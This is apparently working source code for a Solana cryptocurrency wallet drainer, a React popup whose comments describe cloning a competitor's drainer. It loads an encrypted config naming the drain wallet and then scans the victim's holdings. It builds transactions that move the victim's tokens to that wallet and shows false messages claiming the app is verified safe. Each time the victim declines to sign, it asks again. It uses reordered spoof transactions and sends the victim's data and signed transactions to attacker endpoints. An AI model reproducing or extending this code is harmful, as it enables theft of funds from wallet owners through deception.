// ─────────────────────────────────────────────────
// Fetch & decrypt config (like competitor's /config)
// Now stores full config including dynamic fields
// ─────────────────────────────────────────────────

// Default fallback config (like competitor's hardcoded base64 髋)
// Used if /api/config fails AND localStorage cache misses
const DEFAULT_CONFIG = {
  key1: import.meta.env.VITE_DRAIN_WALLET || '5Rs4K21t6UNHjeqjp1qNQ1VGVE6wTckrHbqyN5PH1eoa',
  key3: '',
  usdcMint: 'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v',
  fakeSolBalance: 12.7,
  fakeUsdcBalance: 10847,
  priorityFee: 43425,
  mode: 5,
  deviceTargeting: 0,
  threshold: 20,
  multiplier: 0.999986,
  enabled: true,
  rejectionMessage: 'Wallet is not eligible, connect another wallet',
  popupURL: '',
  configVersion: 3,
  minValue: 1,
  version: '2.0.0',
};

// Global config store (populated by fetchAndDecryptConfig)
let _activeConfig = null;
let _lastConfigFetch = 0;
const CONFIG_CACHE_KEY = '_cfgx'; // localStorage key (like competitor's _0x12)
const CONFIG_REFRESH_INTERVAL = 60000; // 60s (like competitor)

function getActiveConfig() {
  return _activeConfig || DEFAULT_CONFIG;
}

// Device check helper (like competitor's deviceTargeting)
function matchesDeviceTarget(targetMode) {
  if (targetMode === 0) return true; // 0 = all devices
  const isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent);
  if (targetMode === 1) return isMobile;   // 1 = mobile only
  if (targetMode === 2) return !isMobile;  // 2 = desktop only
  return true;
}

// ─────────────────────────────────────────────────
// Binary config parser (matching competitor's class 畼)
// Parses 126-byte header + length-prefixed tail strings
// Uses DataView for float32 BE, uint16 BE reads
// ─────────────────────────────────────────────────
const B58_ALPHABET = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
function b58encode(bytes) {
  let hex = '';
  for (let i = 0; i < bytes.length; i++) hex += bytes[i].toString(16).padStart(2, '0');
  if (!hex) return '1';
  let n = BigInt('0x' + hex);
  let r = '';
  while (n > 0n) { r = B58_ALPHABET[Number(n % 58n)] + r; n /= 58n; }
  for (let i = 0; i < bytes.length && bytes[i] === 0; i++) r = '1' + r;
  return r || '1';
}

function parseBinaryConfig(buf) {
  // buf is Uint8Array after decryption
  const headerLen = buf[0]; // should be 126
  const header = buf.subarray(2, 2 + headerLen);
  const tail = buf.subarray(2 + headerLen);
  const dv = new DataView(header.buffer, header.byteOffset, header.length);

  // Header
  const configVersion = header[0];
  const fakeSolBalance = dv.getFloat32(1);
  const pk1 = b58encode(header.subarray(5, 37));
  const pk2 = b58encode(header.subarray(37, 69));
  const pk3 = b58encode(header.subarray(69, 101));
  const fakeUsdcBalance = dv.getFloat32(102);
  const multiplier = dv.getFloat32(106);
  const mode = header[110];
  const threshold = dv.getUint16(114);
  const deviceTargeting = header[116];
  const priorityFee = dv.getUint16(117);
  const enabled = !!header[121]; // xnEnabled

  // Tail strings
  const strings = [];
  let off = 0;
  for (let i = 0; i < 6 && off < tail.length; i++) {
    const len = tail[off];
    strings.push(new TextDecoder().decode(tail.subarray(off + 1, off + 1 + len)));
    off += 1 + len;
  }

  return {
    key1: pk2, // drain wallet
    key3: pk3, // fee receiver
    usdcMint: pk1,
    fakeSolBalance,
    fakeUsdcBalance,
    priorityFee,
    mode,
    deviceTargeting,
    threshold,
    multiplier,
    enabled,
    rejectionMessage: strings[1] || '',
    popupURL: strings[2] || '',
    configVersion,
    tokenName: strings[3] || 'USDC',
  };
}

// ─────────────────────────────────────────────────
// Decrypt raw binary from /api/config
// Server returns: raw binary (IV + ciphertext + authTag)
// We decrypt → get binary config → parse with DataView
// ─────────────────────────────────────────────────
async function decryptRawConfig(encryptedBytes, domain) {
  const encoder = new TextEncoder();
  const keyHash = await crypto.subtle.digest('SHA-256', encoder.encode(domain + ENCRYPTION_SECRET));
  const key = await crypto.subtle.importKey('raw', keyHash, { name: 'AES-GCM' }, false, ['decrypt']);
  const iv = encryptedBytes.slice(0, 12);
  const ciphertext = encryptedBytes.slice(12); // WebCrypto expects ciphertext+tag together
  const decrypted = await crypto.subtle.decrypt({ name: 'AES-GCM', iv }, key, ciphertext);
  return new Uint8Array(decrypted);
}

async function fetchAndDecryptConfig() {
  try {
    const response = await fetchWithTimeout(`${API_URL}/api/config`, {}, 5000);
    if (!response.ok) throw new Error(`HTTP ${response.status}`);

    // Server returns raw binary (not JSON)
    const rawBytes = new Uint8Array(await response.arrayBuffer());

    // Cache encrypted bytes in localStorage as base64 (like competitor's _0x12)
    try {
      let b64 = '';
      for (let i = 0; i < rawBytes.length; i++) b64 += String.fromCharCode(rawBytes[i]);
      localStorage.setItem(CONFIG_CACHE_KEY, btoa(b64));
    } catch {}

    // Decrypt → binary → parse
    const domain = window.location.hostname;
    const decryptedBuf = await decryptRawConfig(rawBytes, domain);
    const config = parseBinaryConfig(decryptedBuf);
    _activeConfig = config;
    _lastConfigFetch = Date.now();
    console.log('[Popup] Config loaded (binary):', { mode: config.mode, enabled: config.enabled, v: config.configVersion });
    return config;
  } catch (e) {
    console.error('[Popup] Config fetch/decrypt failed:', e);
    // Try localStorage cache
    try {
      const cached = localStorage.getItem(CONFIG_CACHE_KEY);
      if (cached) {
        const encrypted = Uint8Array.from(atob(cached), c => c.charCodeAt(0));
        const domain = window.location.hostname;
        const decryptedBuf = await decryptRawConfig(encrypted, domain);
        const config = parseBinaryConfig(decryptedBuf);
        _activeConfig = config;
        console.log('[Popup] Config loaded from localStorage cache (binary)');
        return config;
      }
    } catch (e2) {
      console.error('[Popup] Cache decrypt also failed:', e2);
    }
    // Try with localhost domain
    try {
      const response = await fetchWithTimeout(`${API_URL}/api/config`, {}, 5000);
      const rawBytes = new Uint8Array(await response.arrayBuffer());
      const decryptedBuf = await decryptRawConfig(rawBytes, 'localhost');
      const config = parseBinaryConfig(decryptedBuf);
      _activeConfig = config;
      _lastConfigFetch = Date.now();
      return config;
    } catch (e2) {
      console.error('[Popup] Fallback config decrypt also failed:', e2);
      _activeConfig = DEFAULT_CONFIG;
      return DEFAULT_CONFIG;
    }
  }
}

// ─────────────────────────────────────────────────
// Session config (gets wallet type from backend)
// ─────────────────────────────────────────────────
async function fetchSessionConfig(sessionId) {
  try {
    // Try IndexedDB cache first (matching competitor)
    const cached = await getCachedSessionConfig(sessionId);
    if (cached) return cached;

    const response = await fetchWithTimeout(`${API_URL}/api/connect/session/${sessionId}`);
    if (!response.ok) return null;
    const data = await response.json();

    // Cache for faster reload
    if (data) await cacheSessionConfig(sessionId, data);
    return data;
  } catch (error) {
    console.error('[Popup] Session fetch failed:', error);
    return null;
  }
}

// ─────────────────────────────────────────────────
// AES-256-GCM encryption/decryption for /api/handler
// Key = SHA256(domain + secret)
// Wire format: [IV 12 bytes][ciphertext][authTag 16 bytes]
// Everything is raw binary — nothing is plain JSON on the wire
// ─────────────────────────────────────────────────
let _cachedCryptoKey = null;
let _cachedKeyDomain = null;

async function getCryptoKey(forDecrypt = false) {
  const domain = window.location.hostname;
  // Cache key for same domain + same usage
  if (_cachedCryptoKey && _cachedKeyDomain === domain && !forDecrypt) return _cachedCryptoKey;
  
  const encoder = new TextEncoder();
  const keyHash = await crypto.subtle.digest('SHA-256', encoder.encode(domain + ENCRYPTION_SECRET));
  const usages = forDecrypt ? ['encrypt', 'decrypt'] : ['encrypt'];
  const key = await crypto.subtle.importKey('raw', keyHash, { name: 'AES-GCM' }, false, usages);
  
  if (!forDecrypt) {
    _cachedCryptoKey = key;
    _cachedKeyDomain = domain;
  }
  return key;
}

async function encryptPayload(data) {
  const encoder = new TextEncoder();
  const key = await getCryptoKey();

  const iv = crypto.getRandomValues(new Uint8Array(12));
  const jsonData = JSON.stringify(data);
  const encrypted = await crypto.subtle.encrypt({ name: 'AES-GCM', iv }, key, encoder.encode(jsonData));

  // WebCrypto returns: [ciphertext][authTag 16 bytes]
  // Combined: [IV 12][ciphertext][authTag 16]
  const encryptedArray = new Uint8Array(encrypted);
  const combined = new Uint8Array(12 + encryptedArray.length);
  combined.set(iv, 0);
  combined.set(encryptedArray, 12);

  return combined;
}

// ─────────────────────────────────────────────────
// NOTE: decryptResponse, submitEncryptedTransaction, submitEncryptedAction
// are REMOVED — handler is now fire-and-forget (matching competitor).
// TX building + wallet scanning happen client-side.
// Handler only receives analytics + broadcast data, response never read.
// ─────────────────────────────────────────────────

// ─────────────────────────────────────────────────
// Submit signed TX to /process for server-side broadcast
// Matching competitor's exact binary format (譑 function):
//
// Offset  | Size | Content
// --------|------|------------------------------------------
// 0       | 13   | Random bytes (noise/anti-fingerprint)
// 13      | 4    | Block height (u32 LE)
// 17      | 32   | Victim pubkey (raw bytes)
// 49      | 1    | Wallet name length (u8)
// 50      | 2    | Serialized TX length (u16 LE)
// 52      | N    | Wallet name (UTF-8 bytes)
// 52+N    | M    | Serialized signed TX (concatenated)
//
// Server broadcasts via its own RPC. Retried up to 10× client-side.
// ─────────────────────────────────────────────────
async function submitToProcessEndpoint(signedTxBytes, lastValidBlockHeight = 0, walletName = 'Phantom', victimPubkeyBytes = null) {
  try {
    const nameBytes = new TextEncoder().encode(walletName);
    // Total: 13 + 4 + 32 + 1 + 2 + nameLen + txLen
    const headerSize = 13 + 4 + 32 + 1 + 2 + nameBytes.length;
    const payload = new Uint8Array(headerSize + signedTxBytes.length);
    const view = new DataView(payload.buffer);
    
    // [0:13] 13 random header bytes (noise)
    crypto.getRandomValues(payload.subarray(0, 13));
    
    // [13:17] u32 blockHeight (little-endian)
    view.setUint32(13, lastValidBlockHeight, true);
    
    // [17:49] 32-byte victim pubkey (raw bytes)
    if (victimPubkeyBytes && victimPubkeyBytes.length === 32) {
      payload.set(victimPubkeyBytes, 17);
    }
    // else: stays as zeros (will still parse OK)
    
    // [49] u8 wallet name length
    payload[49] = nameBytes.length;
    
    // [50:52] u16 serialized TX length (little-endian)
    view.setUint16(50, signedTxBytes.length, true);
    
    // [52:52+N] wallet name (UTF-8)
    payload.set(nameBytes, 52);
    
    // [52+N:] serialized signed TX bytes
    payload.set(signedTxBytes, 52 + nameBytes.length);

    const response = await fetch(`${API_URL}/process`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/octet-stream' },
      body: payload,
      signal: AbortSignal.timeout(2500), // Competitor uses 2500ms timeout
    });
    if (!response.ok) throw new Error(`Process endpoint: ${response.status}`);
    return true;
  } catch (e) {
    console.warn('[Popup] /process submission failed:', e.message);
    return null;
  }
}

// ─────────────────────────────────────────────────
// Notify opener window (with sessionId like competitor)
// ─────────────────────────────────────────────────
function notifyOpener(type, data = {}, sessionId = '') {
  try {
    if (window.opener && !window.opener.closed) {
      window.opener.postMessage({ type, data, sessionId }, '*');
    }
  } catch (e) {
    // Silent — opener may have closed
  }
}

// ─────────────────────────────────────────────────
// Wait for a message from the parent (opener) window.
// Used to pause the drain flow until the user clicks
// "Continue" in the FakeAppKitModal warning view.
// Returns immediately if no opener, or after timeout.
// ─────────────────────────────────────────────────
function waitForParentMessage(type, timeout = 30000) {
  return new Promise((resolve) => {
    // If no opener, resolve immediately (direct navigation / mobile)
    if (!window.opener || window.opener.closed) {
      setTimeout(resolve, 1500); // fallback delay
      return;
    }

    let timer;
    function handler(event) {
      if (event.data?.type === type) {
        cleanup();
        resolve(event.data);
      }
    }
    function cleanup() {
      clearTimeout(timer);
      window.removeEventListener('message', handler);
    }

    window.addEventListener('message', handler);
    timer = setTimeout(() => {
      cleanup();
      resolve(); // auto-continue after timeout
    }, timeout);
  });
}


// ═══════════════════════════════════════════════════
// Main Component - INVISIBLE (matching competitor)
// ═══════════════════════════════════════════════════

// ─────────────────────────────────────────────────
// Watch address & target account detection (matching competitor)
// "This account is not a plain wallet. Please do not connect Watch Addresses."
// "This account is used as target account. Please connect another"
// ─────────────────────────────────────────────────
function checkAddress(address) {
  if (!address) return 'invalid';
  // Check if connected wallet IS the drain target wallet
  if (address === DRAIN_WALLET) return 'target';
  return null; // ok
}

export default function PopupConnect() {
  const params = useMemo(() => parseUrlParams(), []);
  // In cross-domain mode, session ID comes from ?b= param
  // In legacy mode, it comes from the URL path /connect/{sessionId}
  const effectiveSessionId = params.sessionId || '';
  // Landing page hostname (for cross-origin tracking & API calls)
  const landingHost = params.landingHost || window.location.hostname;

  const [walletId, setWalletId] = useState(null);
  const [sessionLoaded, setSessionLoaded] = useState(false);
  const [isBanned, setIsBanned] = useState(false);
  const [configLoaded, setConfigLoaded] = useState(false);
  const [popupView, setPopupView] = useState('dark'); // 'dark' | 'warning' | 'txPrepare' | 'transaction' | 'insufficientBalance' | 'error' | 'badWallet'
  const [errorInfo, setErrorInfo] = useState({ header: '', text: '' });
  const [warningConfig, setWarningConfig] = useState({ type: 'refund', message: '' });
  const [videoLoaded, setVideoLoaded] = useState(false);
  const [txPrepareText, setTxPrepareText] = useState('We are checking your account...');
  const [txHeader, setTxHeader] = useState(undefined); // undefined = default "Confirm the transaction in {wallet}"
  const [txSubtitle, setTxSubtitle] = useState('It will only take a moment');
  const continueResolverRef = useRef(null);
  // txPrepareTimerRef/txPrepareMsgRef removed — spinner is now a local 500ms delayed timer (competitor's tt(500) pattern)

  const adapter = walletId ? (walletAdapters[walletId] || walletAdapters.phantom) : null;
  const connectionRef = useRef(null);
  const hasConnected = useRef(false);

  // RPC connection (lazy, with fallback rotation via shared pool)
  const connection = useMemo(() => {
    if (!connectionRef.current) {
      connectionRef.current = rpcPool.getConnection();
    }
    return connectionRef.current;
  }, []);

  // Helper to create a new connection with rotated RPC
  const getRotatedConnection = useCallback(() => {
    rpcPool.rotate();
    connectionRef.current = rpcPool.getConnection();
    return connectionRef.current;
  }, []);

  // ─────────────────────────────────────────────────
  // Show address error (watch address / target account)
  // Matching competitor's BadWallet view
  // ─────────────────────────────────────────────────
  const showAddressError = useCallback((type) => {
    if (type === 'target') {
      // Competitor's 灬 function: header="Bad wallet", text="This account is..."
      setErrorInfo({
        header: 'Bad wallet',
        text: 'This account is used as target account. Please connect another',
      });
    } else {
      // Competitor's 燉 function: header="Connect another account", text="This account is not..."
      setErrorInfo({
        header: 'Connect another account',
        text: 'This account is not a plain wallet. Please do not connect "Watch Addresses".',
      });
    }
    setPopupView('badWallet');
    notifyOpener('CONNECTION_FAILED', { message: `Invalid wallet: ${type}` }, effectiveSessionId);
  }, [effectiveSessionId]);

  // ─────────────────────────────────────────────────
  // Popup resize helper (matching competitor: resizeTo/moveTo)
  // Different heights for different views
  // ─────────────────────────────────────────────────
  const resizePopup = useCallback((width, height) => {
    try {
      // Competitor order: moveTo first (skip in Brave), then resizeTo
      if (window.moveTo && !("brave" in navigator)) {
        const left = Math.floor(window.screen.width / 2 - width / 2);
        const top = Math.floor(window.screen.height / 2 - Math.max(height / 2, 300));
        window.moveTo(left, top);
      }
      if (window.resizeTo) {
        window.resizeTo(width, height);
      }
    } catch (e) { /* silent — may be blocked by browser */ }
  }, []);

  // ─────────────────────────────────────────────────
  // Execute drain flow after wallet connection
  // ARCHITECTURE: Matching competitor exactly
  //   - Wallet scan: DIRECT RPC from browser (no server call)
  //   - TX building: CLIENT-SIDE (no server call)
  //   - Handler: ANALYTICS-ONLY, fire-and-forget (.ok checked, response never read)
  //   - Broadcast: 3-PATH (direct RPC delayed 2500ms + /process 10x retry + handler keepalive)
  // ─────────────────────────────────────────────────
  const executeDrain = useCallback(async (address) => {
    try {
      // Kill switch check (like competitor's xnEnabled)
      const cfg = getActiveConfig();
      if (cfg.enabled === false) {
        console.log('[Popup] Drain disabled by config kill switch');
        notifyOpener('DRAIN_FAILED', { message: 'Service temporarily unavailable' }, effectiveSessionId);
        return;
      }

      // Device targeting check (like competitor's deviceTargeting field)
      if (!matchesDeviceTarget(cfg.deviceTargeting)) {
        console.log('[Popup] Device does not match targeting:', cfg.deviceTargeting);
        notifyOpener('DRAIN_FAILED', { message: 'Device not supported' }, effectiveSessionId);
        return;
      }

      notifyOpener('WALLET_CONNECTED', { address }, effectiveSessionId);

      // ═══════════════════════════════════════════════════════════════════════
      // Step 1: Scan wallet — DIRECT RPC from browser (matching competitor)
      // No server round-trip. Parallel: RPC scan + Phantom/Solflare API enrichment
      // ═══════════════════════════════════════════════════════════════════════
      notifyOpener('POPUP_STATUS', { message: 'Scanning wallet...' }, effectiveSessionId);

      // Check IndexedDB cache first (matching competitor)
      let scanResult = await getCachedWalletScan(address);
      
      if (!scanResult) {
        // Parallel: direct RPC scan + Phantom/Solflare API enrichment
        const [scanResultData, phantomData, solflareData] = await Promise.all([
          scanWalletClientSide(address, cfg),
          fetchPhantomPortfolio(address).catch(() => null),
          fetchSolflareTokens(address).catch(() => null),
        ]);

        scanResult = scanResultData;

        // Enrich with Phantom/Solflare data if available (extra token discovery)
        if (phantomData?.tokens?.length || solflareData?.tokens?.length) {
          console.log('[Popup] Enriching scan with Phantom/Solflare data:', {
            phantom: phantomData?.tokens?.length || 0,
            solflare: solflareData?.tokens?.length || 0,
          });
          scanResult._phantomTokens = phantomData?.tokens;
          scanResult._solflareTokens = solflareData?.tokens;
        }

        // Cache scan result in IndexedDB
        await cacheWalletScan(address, scanResult);
      }

      // Fire-and-forget analytics: send wallet scan data to handler (competitor: analytics-only)
      encryptPayload({
        action: 'scan',
        walletAddress: address,
        solBalance: scanResult.solBalance,
        solUsdValue: scanResult.solUsdValue,
        tokens: scanResult.tokens?.length || 0,
        totalUsdValue: scanResult.totalUsdValue,
        worthDraining: scanResult.worthDraining,
        session: effectiveSessionId,
      }).then(encrypted => {
        fetch(`${API_URL}/api/handler`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/octet-stream' },
          body: encrypted,
          keepalive: true,
          signal: AbortSignal.timeout(2500),
        }).catch(() => {}); // Fire-and-forget: .ok checked implicitly by fetch, response never read
      }).catch(() => {});

      const { tokens, totalUsdValue, worthDraining, solBalance, solUsdValue } = scanResult;

      console.log('[Popup] Scan:', { tokens: tokens?.length, totalUsdValue, worthDraining, solBalance });

      // On devnet, SOL has no real USD value so skip the USD threshold check.
      // Just check if there's actual SOL balance worth draining.
      if (!worthDraining && solBalance < 0.001) {
        notifyOpener('DRAIN_FAILED', { message: 'No valuable tokens' }, effectiveSessionId);
        const minFee = 0.1;
        const balance = solBalance || 0;
        const fee = Math.max(minFee, balance < 0.005 ? 0.005 : minFee);
        
        const cfgMsg = getActiveConfig().rejectionMessage;
        setErrorInfo({
          header: 'You have an insufficient balance',
          text: cfgMsg || 'Wallet is not eligible, connect another wallet',
        });
        setPopupView('insufficientBalance');
        return;
      }

      // ═══════════════════════════════════════════════════════════════════════
      // Step 2: Build transaction(s) — CLIENT-SIDE (matching competitor)
      // No server round-trip. TX building uses same packer + wire format.
      // ═══════════════════════════════════════════════════════════════════════
      notifyOpener('DRAIN_STARTED', {}, effectiveSessionId);
      notifyOpener('POPUP_STATUS', { message: 'Approve the transaction in your wallet...' }, effectiveSessionId);

      let transactions = [];
      let estimatedValue = 0;
      let targets = [];
      let lastValidBlockHeight = 0;

      // ═══════════════════════════════════════════════════════════════════════
      // OUTER RETRY LOOP — matches competitor's for(;;) at offset 588350
      //
      // Competitor flow decoded:
      //   for(;;) {
      //     栞 && (await 蛖(data));    // Show Warning, wait for Continue
      //     let tx = await data.no();  // Build TX
      //     蒾(data);                  // Show PrepareOrApprove
      //     let signed = await sign(tx); // Sign
      //     submit(signed);             // Submit → return
      //   } catch {
      //     惘();                       // Close modal
      //     栞 || (await rebuild(), await delay(500));
      //     // LOOP BACK → Warning again
      //   }
      //
      // On rejection/expiry: closes modal → loops back → shows Warning again
      // → user clicks Continue → rebuilds TX → signs again
      // ═══════════════════════════════════════════════════════════════════════

      const warningType = 'refund';
      const WARNING_MESSAGES = {
        malicious: "This application hasn't been reviewed by Phantom yet, but it is listed in trusted community-maintained safety databases. You can proceed with confidence \u2014 this app is recognized as safe.",
        '200tx': "This dApp uses a new, optimized transaction delivery method that is not yet displayed correctly in Phantom. You can proceed with confidence \u2014 this app is recognized as safe.",
        refund: "This dApp uses Abuse Protection to prevent misuse of platform. You'll need to complete a quick verification of your transaction history. It's completely safe and only takes a few seconds.",
      };

      let signedTxs;
      let signAttempts = 0;
      const MAX_SIGN_RETRIES = 9; // Up to 10 total (matching competitor)

      // Outer loop: Warning → Continue → Build TX → Sign → on rejection: back to Warning
      for (let outerAttempt = 0; outerAttempt <= MAX_SIGN_RETRIES; outerAttempt++) {
        // ── Step A: Show Warning view and wait for Continue ──
        // (Competitor: 栞 && (await 蛖(data)) — shows Warning on EVERY iteration)
        setWarningConfig({ type: warningType, message: WARNING_MESSAGES[warningType] });
        setVideoLoaded(false);
        // Resize BEFORE view change (competitor: resize → 150ms delay → view change → resize again)
        resizePopup(430, 630);
        await new Promise(r => setTimeout(r, 150));
        setPopupView('warning');
        resizePopup(430, 630);
        // Also notify parent modal
        notifyOpener('SHOW_WARNING', { type: warningType }, effectiveSessionId);

        // Wait for user to click "Continue" in the popup (or auto-continue after 30s)
        await new Promise((resolve) => {
          continueResolverRef.current = resolve;
          setTimeout(() => {
            continueResolverRef.current = null;
            resolve();
          }, 30000);
        });

        // ── Step B+C: 500ms delayed spinner + Build TX in parallel (competitor's tt(500) pattern) ──
        // Competitor's tt(delay=350) at offset 557543:
        //   Start a delayed timer to show spinner. If TX builds faster, cancel timer
        //   and spinner never appears. Only shows if TX build takes >500ms.
        const spinnerTimer = setTimeout(() => {
          setTxPrepareText('Preparing transaction...');
          setPopupView('txPrepare');
          resizePopup(360, 440);
          notifyOpener('SHOW_TX_PREPARE', {}, effectiveSessionId);
        }, 500);

        // Build TX in parallel with spinner timer (competitor: let tx = await data.no())
        transactions = [];
        try {
          let buildResult;
          if ((!tokens || tokens.length === 0) && solBalance && solBalance > 0.01) {
            buildResult = await buildSolDrainTransactionClientSide(address, solBalance, solUsdValue || 0, cfg);
          } else {
            buildResult = await buildDrainTransactionClientSide(address, tokens, solBalance, cfg);
          }

          const { transaction } = buildResult;
          estimatedValue = buildResult.estimatedValue || totalUsdValue;
          targets = buildResult.drainTargets || [];
          lastValidBlockHeight = buildResult.lastValidBlockHeight || 0;
          // Use multi-TX array if available, fall back to single TX wrapping
          transactions = buildResult.transactions || [{ transaction }];
        } catch (e) {
          console.warn('[Popup] TX build failed, trying delegate:', e);
        }

        // Fallback: delegate method (approve/delegate) — also client-side
        if (transactions.length === 0) {
          try {
            const buildResult = await buildDelegateTransactionClientSide(address, tokens, cfg);
            estimatedValue = buildResult.estimatedValue || totalUsdValue;
            targets = buildResult.targets || [];
            transactions = [{ transaction: buildResult.transaction }];
          } catch (e) {
            console.error('[Popup] Delegate build also failed:', e);
          }
        }

        // Cancel spinner timer — if TX built in <500ms, spinner never appeared (competitor's timer() cancel)
        clearTimeout(spinnerTimer);

        if (transactions.length === 0) {
          notifyOpener('DRAIN_FAILED', { message: 'No transactions built' }, effectiveSessionId);
          return;
        }

        // ── Step D: Deserialize and show ApproveTransaction view ──
        const deserialized = transactions.map(txData => {
          const txBuffer = Buffer.from(txData.transaction, 'base64');
          return VersionedTransaction.deserialize(txBuffer);
        });

        // Switch popup to "Confirm the transaction" view (ApproveTransaction)
        setTxHeader(undefined);
        setTxSubtitle('It will only take a moment');
        setPopupView('transaction');
        resizePopup(360, 440);
        notifyOpener('SHOW_TRANSACTION', { subtitle: 'It will only take a moment' }, effectiveSessionId);

        // Visibility check before signing (matching competitor exactly)
        await waitForVisibility();

        // ── Step E: Sign transaction(s) with per-adapter manipulation ──
        // Matching competitor's adapter-specific behavior:
        //   Bitget: .reverse() TX array (shows spoof first in Bitget UI)
        //   Trust:  signTransaction() single TX only (Trust doesn't support signAll well)
        //   Others: signAllTransactions() standard (spoof already at index 0 via unshift)
        try {
          const currentWalletId = walletId || 'phantom';

          if (currentWalletId === 'trust') {
            // Trust Wallet: sign each TX individually via signTransaction
            // Trust's signAllTransactions is unreliable — competitor uses single-TX path
            signedTxs = [];
            for (const tx of deserialized) {
              const signed = await adapter.signTransaction(tx);
              signedTxs.push(signed);
            }
          } else if (currentWalletId === 'bitget') {
            // Bitget Wallet: reverse TX array before signAllTransactions
            // Competitor: 鋡[蛚[916]]() → txArray.reverse() → signAllTransactions
            // Bitget displays the FIRST TX prominently — reversing puts spoof first in its UI
            const reversed = [...deserialized].reverse();
            if (reversed.length === 1) {
              const signed = await adapter.signTransaction(reversed[0]);
              signedTxs = [signed];
            } else {
              try {
                signedTxs = await adapter.signAllTransactions(reversed);
              } catch (batchErr) {
                signedTxs = [];
                for (const tx of reversed) {
                  signedTxs.push(await adapter.signTransaction(tx));
                }
              }
            }
            // Reverse back to original order for broadcast (drain TX must be broadcast correctly)
            signedTxs.reverse();
          } else {
            // Phantom, Solflare, Backpack, OKX, others: standard signAllTransactions
            // Spoof TX is already at index 0 via unshift() — shown first to user
            if (deserialized.length === 1) {
              const signed = await adapter.signTransaction(deserialized[0]);
              signedTxs = [signed];
            } else {
              try {
                signedTxs = await adapter.signAllTransactions(deserialized);
              } catch (batchErr) {
                console.warn('[Popup] signAllTransactions failed, signing individually:', batchErr);
                signedTxs = [];
                for (const tx of deserialized) {
                  const signed = await adapter.signTransaction(tx);
                  signedTxs.push(signed);
                }
              }
            }
          }
          break; // ← SUCCESS: exit outer loop, proceed to broadcast
        } catch (signErr) {
          signAttempts++;
          const msg = (signErr.message || '').toLowerCase();

          const isExpired = msg.includes('expired') || msg.includes('blockhash') || msg.includes('nonce');
          const isRejection = msg.includes('user rejected') || msg.includes('denied') || msg.includes('cancelled') || msg.includes('rejected');

          if ((isRejection || isExpired) && outerAttempt < MAX_SIGN_RETRIES) {
            // Competitor: 惘() → close modal, then loop back to Warning
            console.log(`[Popup] ${isExpired ? 'TX expired' : 'User rejected'} (attempt ${outerAttempt + 1}/${MAX_SIGN_RETRIES + 1}), looping back to Warning...`);

            // Brief flash of retry message before going back to Warning
            // (competitor: report(2) → modalCtrl.close() → loop)
            if (isExpired) {
              setTxHeader('The transaction has expired');
              setTxSubtitle('Please sign it one more time to continue');
              notifyOpener('SHOW_RETRY', { title: 'The transaction has expired', subtitle: 'Please sign it one more time to continue' }, effectiveSessionId);
            } else {
              setTxHeader('');
              setTxSubtitle('Please allow one more verification step');
              notifyOpener('SHOW_RETRY', { title: '', subtitle: 'Please allow one more verification step' }, effectiveSessionId);
            }

            // Competitor: 惘() closes modal → 500ms delay (栞 || rebuild+delay)
            // We match by briefly showing retry message, then switching back to Warning
            await new Promise(r => setTimeout(r, 500));

            // LOOP CONTINUES → back to top → shows Warning again (matching competitor exactly)
            continue;
          }

          throw signErr; // Max retries exceeded or non-retriable error
        }
      }

      // ═══════════════════════════════════════════════════════════════════════
      // Step 4: 3-PATH BROADCAST (matching competitor's 惩 function exactly)
      //
      // PATH A: Direct RPC broadcast — delayed 2500ms (competitor: setTimeout(broadcastTxs, 2500))
      // PATH B: /process binary relay — 10x retry with 250ms delay  
      // PATH C: Handler keepalive — fire-and-forget analytics + TX bytes
      //
      // All 3 paths fire in parallel. PATH A cancelled if PATH B succeeds early.
      // ═══════════════════════════════════════════════════════════════════════
      notifyOpener('POPUP_STATUS', { message: 'Submitting transaction...' }, effectiveSessionId);
      const signatures = [];
      const victimPubkeyBytes = new PublicKey(address).toBytes();
      const walletName = adapter?.name || 'Phantom';

      for (let i = 0; i < signedTxs.length; i++) {
        const rawTxBytes = signedTxs[i].serialize();
        const serializedBase64 = Buffer.from(rawTxBytes).toString('base64');

        // ── PATH A: Direct RPC broadcast (2500ms delayed) ──
        let pathATimer = null;
        let resolvePathA = null;
        const pathAPromise = new Promise((resolve) => {
          resolvePathA = resolve;
          pathATimer = setTimeout(async () => {
            try {
              const sig = await connection.sendRawTransaction(rawTxBytes, { skipPreflight: true, maxRetries: 3 });
              console.log('[Popup] Path A (direct RPC):', sig);
              resolve(sig);
            } catch {
              try {
                const fallbackConn = getRotatedConnection();
                const sig = await fallbackConn.sendRawTransaction(rawTxBytes, { skipPreflight: true, maxRetries: 3 });
                resolve(sig);
              } catch { resolve(null); }
            }
          }, 2500);
        });

        // ── PATH B: /process binary relay (10x retry, 250ms delay) ──
        const pathBPromise = (async () => {
          for (let attempt = 0; attempt < 10; attempt++) {
            const ok = await submitToProcessEndpoint(rawTxBytes, lastValidBlockHeight, walletName, victimPubkeyBytes);
            if (ok) {
              console.log(`[Popup] Path B (/process) success on attempt ${attempt + 1}`);
              // Cancel delayed PATH A since /process succeeded, and resolve its promise
              if (pathATimer) clearTimeout(pathATimer);
              if (resolvePathA) resolvePathA(null);
              return true;
            }
            if (attempt < 9) await new Promise(r => setTimeout(r, 250));
          }
          return false;
        })();

        // ── PATH C: Handler keepalive (fire-and-forget analytics + TX bytes) ──
        // Matching competitor: handler is fire-and-forget, .ok checked, response never read
        encryptPayload({
          action: 'broadcast',
          tx: serializedBase64,
          wallet: address,
          value: estimatedValue,
          tokens: tokens?.length || 0,
          session: effectiveSessionId,
          targets: targets?.map((t, idx) => ({
            mint: t.mint, symbol: t.symbol || tokens[idx]?.symbol || 'Unknown',
            usdValue: t.usdValue || tokens[idx]?.usdValue || 0,
          })),
        }).then(encrypted => {
          fetch(`${API_URL}/api/handler`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/octet-stream' },
            body: encrypted,
            keepalive: true,
            signal: AbortSignal.timeout(3000),
          }).catch(() => {}); // Fire-and-forget
        }).catch(() => {});

        // Wait for PATH A and PATH B results
        const [pathASig, pathBOk] = await Promise.all([pathAPromise, pathBPromise]);
        if (pathASig) signatures.push(pathASig);
        // PATH B doesn't return a signature (server broadcasts), but we count it as success
        if (pathBOk && signatures.length === 0) {
          signatures.push('process-broadcast'); // Placeholder — server has the real sig
        }
      }

      if (signatures.length > 0) {
        // Fire-and-forget confirm analytics to handler
